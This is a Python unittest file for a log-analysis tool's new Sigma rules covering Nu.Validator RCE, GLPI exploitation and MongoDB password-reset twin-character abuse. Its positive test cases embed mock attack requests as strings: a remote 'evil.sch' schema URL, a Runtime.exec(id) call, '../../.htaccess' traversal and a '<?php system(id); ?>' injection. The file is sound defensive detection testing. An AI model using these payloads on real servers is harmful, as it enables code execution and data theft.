"""2026-12-30 HawkEye 매일 보안 업그레이드 — 신규 Sigma 룰 회귀 테스트.

표준 라이브러리 unittest 만 사용한다. 모든 공격 로그는 문자열로 만든
**모의 로그**이며 실제 서버·외부 서비스에 어떤 요청도 보내지 않는다.

실행:
    cd hawkeye
    python3 -m unittest discover -s tests -v
"""

from __future__ import annotations

import sys
import unittest
from pathlib import Path

PROJECT_ROOT = Path(__file__).resolve().parents[1]
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from hawkeye import analyze_file, analyze_text  # noqa: E402
from hawkeye.rules import load_default_rules  # noqa: E402

RULES_DIR = PROJECT_ROOT / "rules" / "sigma"
SAMPLES = PROJECT_ROOT / "samples"

NEW_RULE_FILES = {
    "sigma_nu_validator_schema_rce.yml": "Nu.Validator 스키마·프리셋 파라미터 원격 코드 실행 시도",
    "sigma_glpi_exploit.yml": "GLPI 파일 삭제·세션/로그 노출 및 GenericObject PHP 코드 주입 시도",
    "sigma_mongodb_ops_manager_twin_reset.yml": "MongoDB Ops Manager 비밀번호 재설정 유니코드 트윈 문자 악용 시도",
}

# 각 룰을 발동시켜야 하는 모의 공격 로그 (nginx 한 줄 / JSONL 한 줄)
POSITIVE_LOGS = {
    "sigma_nu_validator_schema_rce.yml": [
        # 외부 http 스키마를 지정하는 schema= 파라미터
        '203.0.113.110 - - [30/Dec/2026:09:00:00 +0900] "GET /check?schema=http://198.51.100.23/evil.sch HTTP/1.1" 200 512 "-" "curl/8.4.0"',
        # data: 스킴을 지정하는 preset= 파라미터 (JSONL)
        '{"timestamp":"2026-12-30T09:01:00+09:00","event":"http_request","src_ip":"203.0.113.111",'
        '"path":"/validate","method":"POST","status":200,'
        '"message":"POST /validate?preset=data:text/plain,hello HTTP/1.1"}',
        # file:// 스키마 + Runtime.exec 실행 구문
        '203.0.113.112 - - [30/Dec/2026:09:02:00 +0900] "GET /vnu?schema=file:///tmp/x.sch&x=java.lang.Runtime.getRuntime().exec(id) HTTP/1.1" 500 12 "-" "curl/8.4.0"',
        # URL 인코딩된 schema= + https://
        '203.0.113.113 - - [30/Dec/2026:09:03:00 +0900] "GET /vnu?schema%3dhttps%3a%2f%2f198.51.100.23%2fevil.sch HTTP/1.1" 200 10 "-" "curl/8.4.0"',
    ],
    "sigma_glpi_exploit.yml": [
        # pluginimage.send.php + 경로 조작(.htaccess)
        '203.0.113.120 - - [30/Dec/2026:10:00:00 +0900] "GET /plugins/pluginimage/front/pluginimage.send.php?file=../../.htaccess HTTP/1.1" 200 128 "-" "curl/8.4.0"',
        # /files/_sessions 직접 접근이 200 으로 응답
        '203.0.113.121 - - [30/Dec/2026:10:01:00 +0900] "GET /files/_sessions/sess_abc123 HTTP/1.1" 200 4096 "-" "curl/8.4.0"',
        # /files/_log 직접 접근이 302 로 응답
        '203.0.113.122 - - [30/Dec/2026:10:02:00 +0900] "GET /files/_log/glpi-2026-12-30.log HTTP/1.1" 302 0 "-" "curl/8.4.0"',
        # GenericObject 요청에 PHP 코드 주입
        '{"timestamp":"2026-12-30T10:03:00+09:00","event":"http_request","src_ip":"203.0.113.123",'
        '"path":"/ajax/genericobject.php","method":"POST","status":200,'
        '"message":"POST /ajax/genericobject.php payload=<?php system(id); ?>"}',
    ],
    "sigma_mongodb_ops_manager_twin_reset.yml": [
        # 비밀번호 재설정에서 점 없는 ı(U+0131) 사용
        '{"timestamp":"2026-12-30T11:00:00+09:00","event":"password_reset","src_ip":"203.0.113.130",'
        '"username":"adm\u0131n","result":"requested"}',
        # 계정 등록에서 긴 ſ(U+017F) 사용
        '{"timestamp":"2026-12-30T11:01:00+09:00","event":"account registration","src_ip":"203.0.113.131",'
        '"username":"cl\u017f\u017fs","result":"created"}',
        # JSON \\u 이스케이프 형태
        '{"timestamp":"2026-12-30T11:02:00+09:00","event":"password_reset","src_ip":"203.0.113.132",'
        '"username":"adm\\u0131n","result":"requested"}',
        # URL 인코딩(%c4%b1 / %c5%bf) 형태
        '{"timestamp":"2026-12-30T11:03:00+09:00","event":"password_reset","src_ip":"203.0.113.133",'
        '"username":"adm%C4%B1n","result":"requested"}',
        # PASSWORD_RESET_USERNAME_MISMATCH 이벤트
        '{"timestamp":"2026-12-30T11:04:00+09:00","event":"PASSWORD_RESET_USERNAME_MISMATCH",'
        '"src_ip":"203.0.113.134","username":"admin","result":"mismatch"}',
    ],
}

# 정상 사용이거나 막힌(403·404) 요청 — 새 룰이 오탐을 내면 안 된다.
NEGATIVE_LOGS = [
    # 내장 프리셋(html5)만 쓰는 정상 검증 요청
    '203.0.113.114 - - [30/Dec/2026:09:04:00 +0900] "GET /check?preset=html5&doc=index.html HTTP/1.1" 200 10 "-" "Mozilla/5.0"',
    # 파라미터 이름에 document 가 들어가지만 실행 구문이 아님
    '203.0.113.115 - - [30/Dec/2026:09:05:00 +0900] "GET /check?document=report.pdf HTTP/1.1" 200 10 "-" "Mozilla/5.0"',
    # GLPI 정상 로그인 화면 · 경로 조작 없는 첨부 조회
    '203.0.113.124 - - [30/Dec/2026:10:04:00 +0900] "GET /front/login.php HTTP/1.1" 200 2048 "-" "Mozilla/5.0"',
    '203.0.113.125 - - [30/Dec/2026:10:05:00 +0900] "GET /plugins/pluginimage/front/pluginimage.send.php?id=42&token=abc HTTP/1.1" 200 512 "-" "Mozilla/5.0"',
    # 403·404 로 막힌 세션·로그 파일 열거는 잡지 않는다
    '203.0.113.126 - - [30/Dec/2026:10:06:00 +0900] "GET /files/_sessions/sess_abc123 HTTP/1.1" 403 199 "-" "curl/8.4.0"',
    '203.0.113.127 - - [30/Dec/2026:10:07:00 +0900] "GET /files/_log/glpi.log HTTP/1.1" 404 162 "-" "curl/8.4.0"',
    # GenericObject 일반 조회 (PHP 코드 없음)
    '{"timestamp":"2026-12-30T10:08:00+09:00","event":"http_request","src_ip":"203.0.113.128",'
    '"path":"/ajax/genericobject.php","method":"POST","status":200,'
    '"message":"POST /ajax/genericobject.php ITEMTYPE=Computer&id=5"}',
    # 평범한 영문 사용자 이름의 비밀번호 재설정 · 회원가입 (트윈 문자 없음)
    '{"timestamp":"2026-12-30T11:05:00+09:00","event":"password_reset","src_ip":"203.0.113.135",'
    '"username":"admin","result":"requested"}',
    '{"timestamp":"2026-12-30T11:06:00+09:00","event":"account registration","src_ip":"203.0.113.136",'
    '"username":"minji","result":"created"}',
    # 재설정·등록 문맥이 아닌 일반 로그인 실패에 트윈 문자가 있어도 잡지 않는다
    '{"timestamp":"2026-12-30T11:07:00+09:00","event":"login","src_ip":"203.0.113.137",'
    '"username":"adm\u0131n","result":"failed"}',
]


def sigma_alerts(analysis) -> list:
    return [alert for alert in analysis.alerts if alert.rule_type == "Sigma"]


class NewSigmaRuleFilesTest(unittest.TestCase):
    """새 룰 파일이 모두 로드되고 설명·출처가 들어 있는지 확인한다."""

    @classmethod
    def setUpClass(cls) -> None:
        cls.engine = load_default_rules()

    def test_all_new_rule_files_load_without_issues(self) -> None:
        self.assertEqual(self.engine.issues, [])
        self.assertEqual(self.engine.summary()["sigma"], 11)
        self.assertEqual(self.engine.summary()["yara"], 4)
        self.assertEqual(self.engine.summary()["total"], 15)
        names = [rule.name for rule in self.engine]
        for filename, prefix in NEW_RULE_FILES.items():
            path = RULES_DIR / filename
            self.assertTrue(path.is_file(), filename)
            self.assertTrue(
                any(name.startswith(prefix) for name in names),
                f"{filename} 룰이 엔진에 올라오지 않았습니다",
            )

    def test_new_rules_have_korean_description_and_references(self) -> None:
        rules_by_name = {rule.name: rule for rule in self.engine}
        for filename, prefix in NEW_RULE_FILES.items():
            rule = next(rule for name, rule in rules_by_name.items() if name.startswith(prefix))
            text = (RULES_DIR / filename).read_text(encoding="utf-8")
            self.assertTrue(rule.description.strip(), filename)
            self.assertIn("습니다", rule.description, filename)  # 한국어 설명
            self.assertIn("https://", text, filename)            # 출처 URL 주석
            self.assertEqual(rule.kind, "Sigma", filename)
            self.assertIn("level", text, filename)
            self.assertTrue(rule.references, filename)

    def test_cve_evidence_is_cited(self) -> None:
        evidence = {
            "sigma_nu_validator_schema_rce.yml": ("CVE-2026-161211", "cisa.gov", "GHSA-H42G-X9F9-RGVR"),
            "sigma_glpi_exploit.yml": ("CVE-2020-15175", "CVE-2026-52728", "cisa.gov"),
            "sigma_mongodb_ops_manager_twin_reset.yml": ("CVE-2026-155101", "nvd.nist.gov", "KISA"),
        }
        for filename, needles in evidence.items():
            text = (RULES_DIR / filename).read_text(encoding="utf-8")
            for needle in needles:
                self.assertIn(needle, text, f"{filename} 에 {needle} 근거가 없습니다")


class NewSigmaRuleDetectionTest(unittest.TestCase):
    """신규 Sigma 룰 3종의 탐지/비탐지."""

    @classmethod
    def setUpClass(cls) -> None:
        cls.engine = load_default_rules()

    def _labels(self, text: str) -> set[str]:
        analysis = analyze_text(text, rules=self.engine)
        return {alert.label for alert in sigma_alerts(analysis)}

    def test_positive_mock_logs_fire_each_rule(self) -> None:
        for filename, logs in POSITIVE_LOGS.items():
            prefix = NEW_RULE_FILES[filename]
            for index, log in enumerate(logs):
                with self.subTest(rule=filename, case=index):
                    labels = self._labels(log)
                    self.assertTrue(
                        any(label.startswith(prefix) for label in labels),
                        f"{filename} 룰이 발동하지 않았습니다: {labels}",
                    )

    def test_benign_and_blocked_logs_do_not_fire_new_rules(self) -> None:
        prefixes = tuple(NEW_RULE_FILES.values())
        for log in NEGATIVE_LOGS:
            with self.subTest(log=log[:60]):
                labels = self._labels(log)
                fired = [label for label in labels if label.startswith(prefixes)]
                self.assertEqual(fired, [], f"오탐: {fired}")

    def test_twin_characters_do_not_match_plain_ascii_letters(self) -> None:
        # 점 없는 ı(U+0131)·긴 ſ(U+017F) 는 대소문자 무시 매칭에서 일반 i·s 로 번지면 안 된다.
        for log in (
            '{"timestamp":"2026-12-30T11:08:00+09:00","event":"password_reset","username":"admin"}',
            '{"timestamp":"2026-12-30T11:09:00+09:00","event":"account registration","username":"sasha"}',
        ):
            with self.subTest(log=log[:50]):
                labels = self._labels(log)
                self.assertFalse(any(label.startswith(NEW_RULE_FILES["sigma_mongodb_ops_manager_twin_reset.yml"]) for label in labels))

    def test_alert_severity_is_danger_as_designed(self) -> None:
        expected = {
            "sigma_nu_validator_schema_rce.yml": ("위험", 85),
            "sigma_glpi_exploit.yml": ("위험", 85),
            "sigma_mongodb_ops_manager_twin_reset.yml": ("위험", 75),
        }
        for filename, (severity, score) in expected.items():
            prefix = NEW_RULE_FILES[filename]
            analysis = analyze_text(POSITIVE_LOGS[filename][0], rules=self.engine)
            alert = next(a for a in sigma_alerts(analysis) if a.label.startswith(prefix))
            with self.subTest(rule=filename):
                self.assertEqual(alert.severity, severity)
                self.assertEqual(alert.score, score)
                self.assertTrue(alert.reason.strip())
                self.assertNotIn("\n", alert.reason)
                self.assertTrue(alert.evidence)
                self.assertIn("일치했습니다", alert.reason)


class NewSigmaRuleNoFalsePositiveTest(unittest.TestCase):
    """기존 정상 샘플·공격 샘플에서 새 룰이 오탐을 내지 않는지 확인한다."""

    @classmethod
    def setUpClass(cls) -> None:
        cls.engine = load_default_rules()
        cls.new_prefixes = tuple(NEW_RULE_FILES.values())

    def test_normal_log_stays_safe(self) -> None:
        analysis = analyze_file(SAMPLES / "normal.log", rules=self.engine)
        self.assertEqual(analysis.alerts, [])
        self.assertEqual(analysis.score, 0)
        self.assertEqual(analysis.verdict, "안전")

    def test_attack_spray_has_no_signature_alerts(self) -> None:
        analysis = analyze_file(SAMPLES / "attack_spray.log", rules=self.engine)
        self.assertTrue(all(alert.rule_type == "" for alert in analysis.alerts))

    def test_existing_attack_samples_do_not_trip_new_rules(self) -> None:
        for name in ("mixed_artex.log", "suspicious_enum.log", "attack_spray.log", "normal.log"):
            analysis = analyze_file(SAMPLES / name, rules=self.engine)
            fired = [
                alert.label for alert in sigma_alerts(analysis)
                if alert.label.startswith(self.new_prefixes)
            ]
            with self.subTest(sample=name):
                self.assertEqual(fired, [], f"{name}: {fired}")


if __name__ == "__main__":
    unittest.main(verbosity=2)
